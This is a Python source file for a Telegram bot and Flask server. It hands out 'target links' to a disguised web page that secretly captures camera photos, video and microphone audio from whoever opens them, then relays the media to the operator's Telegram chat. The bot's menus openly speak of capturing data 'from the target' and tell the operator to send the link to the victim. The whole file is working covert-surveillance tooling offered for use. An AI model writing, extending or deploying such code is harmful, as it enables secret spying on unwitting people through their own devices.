import os
import threading
import requests
from flask import Flask, request, jsonify
from flask_cors import CORS
import telebot
from telebot import types
import io

app = Flask(__name__)
CORS(app, resources={r"/upload": {"origins": "*"}})

@app.route('/')
def home():
    return "✅ Premium Elite Bot Server is running 24/7!"

@app.route('/upload', methods=['POST'])
def upload_file():
    try:
        chat_id = request.form.get('chat_id')
        if not chat_id:
            return jsonify({"status": "error"}), 400

        if 'photo' in request.files:
            bot.send_photo(chat_id, request.files['photo'].read(), caption="📸 **Live Capture**", parse_mode="Markdown")
        
        elif 'audio' in request.files:
            audio_data = request.files['audio'].read()
            # Audio ko voice note ki tarah bhejenge taaki direct play ho
            bot.send_voice(chat_id, audio_data, caption="🎙️ **Audio Recorded**")
            
        elif 'video' in request.files:
            video_data = request.files['video'].read()
            # Video ko playable video ki tarah bhejenge
            bot.send_video(chat_id, video_data, supports_streaming=True, caption="🎥 **Video Recorded**")
        
        return jsonify({"status": "success"}), 200
    except Exception as e:
        print("Error:", e)
        return jsonify({"status": "error", "message": str(e)}), 500

def run_flask():
    port = int(os.environ.get("PORT", 8080))
    app.run(host="0.0.0.0", port=port, threaded=True)

threading.Thread(target=run_flask, daemon=True).start()

BOT_TOKEN = os.environ.get("BOT_TOKEN", "YOUR_BOT_TOKEN_HERE") 
WEBSITE_URL = "https://uuntoldvishal.github.io/tech-daily"

CHANNELS = [
    {"name": "Elite Vishal", "url": "https://t.me/elitevishal", "chat_id": "@elitevishal"},
    {"name": "Elite VIP", "url": "https://t.me/+3ACxRd5KaGlhYmM1", "chat_id": None},
    {"name": "Elite Bro", "url": "https://t.me/elitebroooo", "chat_id": "@elitebroooo"}
]

bot = telebot.TeleBot(BOT_TOKEN)
user_states = {}

def check_user_joined(user_id):
    for ch in CHANNELS:
        if ch["chat_id"]:
            try:
                member = bot.get_chat_member(ch["chat_id"], user_id)
                if member.status not in ['member', 'administrator', 'creator']:
                    return False
            except Exception:
                pass 
    return True

def show_actions(chat_id, user_name):
    markup = types.InlineKeyboardMarkup(row_width=1)
    markup.add(
        types.InlineKeyboardButton("📸 Photo Capture (20 Snaps)", callback_data="act_photo"),
        types.InlineKeyboardButton("🎙️ Audio Recording (5s Loops)", callback_data="act_audio"),
        types.InlineKeyboardButton("🎥 Video Recording (5s Loops)", callback_data="act_video"),
        types.InlineKeyboardButton("🔥 Both (Photos + Video)", callback_data="act_both")
    )
    bot.send_message(
        chat_id, 
        f"👑 **Welcome Elite {user_name}!** 👑\n\n"
        f"**Select Capture Mode:**\n"
        f"What type of data do you want to capture from the target?", 
        reply_markup=markup, 
        parse_mode="Markdown"
    )

@bot.message_handler(commands=['start'])
def start_cmd(message):
    chat_id = message.chat.id
    user_id = message.from_user.id
    user_name = message.from_user.first_name or "Brother"
    
    if check_user_joined(user_id):
        show_actions(chat_id, user_name)
    else:
        markup = types.InlineKeyboardMarkup(row_width=1)
        for i, ch in enumerate(CHANNELS, start=1):
            markup.add(types.InlineKeyboardButton(f"📢 Join Channel {i}: {ch['name']}", url=ch['url']))
        markup.add(types.InlineKeyboardButton("✅ Verify & Continue", callback_data="verify_join"))
        
        bot.send_message(
            chat_id, 
            f"👑 **Welcome Elite {user_name}!** 👑\n\n"
            f"To proceed, please join our official channels below and click **Verify & Continue**.", 
            reply_markup=markup, 
            parse_mode="Markdown"
        )

@bot.callback_query_handler(func=lambda call: call.data == "verify_join")
def verify_callback(call):
    if check_user_joined(call.from_user.id):
        bot.delete_message(call.message.chat.id, call.message.message_id)
        show_actions(call.message.chat.id, call.from_user.first_name or "Brother")
    else:
        bot.answer_callback_query(call.id, "❌ Please join all channels first!", show_alert=True)

@bot.callback_query_handler(func=lambda call: call.data.startswith("act_"))
def action_step(call):
    chat_id = call.message.chat.id
    act = call.data.split("_")[1]
    
    # Agar Audio select kiya, toh direct link banao (Camera ka option skip karo)
    if act == 'audio':
        user_states[chat_id] = {"act": act, "cam": "none"}
        generate_link_direct(chat_id, call.message.message_id, act, "none")
    else:
        user_states[chat_id] = {"act": act}
        markup = types.InlineKeyboardMarkup(row_width=2)
        markup.add(
            types.InlineKeyboardButton("🤳 Front Cam", callback_data="cam_front"),
            types.InlineKeyboardButton("📸 Back Cam", callback_data="cam_back")
        )
        bot.edit_message_text(
            "🎯 **Step 2: Select Camera**\n\nWhich camera should be used?", 
            chat_id, 
            call.message.message_id, 
            reply_markup=markup, 
            parse_mode="Markdown"
        )

@bot.callback_query_handler(func=lambda call: call.data.startswith("cam_"))
def camera_step(call):
    chat_id = call.message.chat.id
    cam = call.data.split("_")[1]
    act = user_states[chat_id]["act"]
    user_states[chat_id]["cam"] = cam
    
    generate_link_direct(chat_id, call.message.message_id, act, cam)

def generate_link_direct(chat_id, msg_id, act, cam):
    long_link = f"{WEBSITE_URL}/?id={chat_id}&cam={cam}&act={act}&cache=999"
    
    markup = types.InlineKeyboardMarkup()
    markup.add(types.InlineKeyboardButton("🌐 Open Target Link", url=long_link))
    
    cam_text = cam.upper() if cam != "none" else "N/A"
    
    bot.edit_message_text(
        f"✅ **Target Link Ready!**\n\nSend this link to the target:\n`{long_link}`\n\n**Mode:** {act.upper()}\n**Camera:** {cam_text}", 
        chat_id, 
        msg_id, 
        reply_markup=markup,
        parse_mode="Markdown"
    )

if __name__ == "__main__":
    bot.infinity_polling()
